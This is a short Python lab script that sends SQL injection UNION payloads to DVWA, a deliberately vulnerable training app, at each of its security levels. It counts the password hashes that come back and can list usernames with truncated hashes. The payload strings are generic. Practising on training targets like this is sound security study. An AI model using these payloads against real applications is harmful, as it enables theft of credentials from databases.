# Tries the same two texts on DVWA's SQL injection page at every level, and counts the password hashes that come back.
# python3 sqli.py names   also prints whose hashes they are
import re
import sys
from dvwa import LEVELS, Session

PAGE = "/vulnerabilities/sqli/"
QUOTE = "' UNION SELECT user, password FROM users-- -"        # closes the quote in the query first
NUMBER = "0 UNION SELECT user, password FROM users"           # for a query without quotes


def send(me, level, text):
    if level == "medium":
        return me.post(PAGE, id=text, Submit="Submit")[1]
    if level == "high":                                       # the second window writes it to the session
        me.post(PAGE + "session-input.php", id=text, Submit="Submit")
        return me.get(PAGE)[1]
    me.get(PAGE)                                              # the last level wants a fresh token
    return me.get(PAGE, id=text, Submit="Submit", user_token=me.token)[1]


def hashes(page):
    return re.findall(r"First name: (.*?)<br />Surname: ([0-9a-f]{32})<", page)


print(f"{'level':12}{'with a quote':16}as a number")
for level in LEVELS:
    me = Session(level)
    row = [hashes(send(me, level, text)) for text in (QUOTE, NUMBER)]
    print(f"{level:12}" + "".join(f"{str(len(r)) + ' hashes' if r else '-':16}" for r in row).rstrip())
    found = row[0] or row[1] or found

for user, digest in found if "names" in sys.argv else []:
    print(f"{user:12}{digest[:4]}…")                          # the rest stays out of my pictures
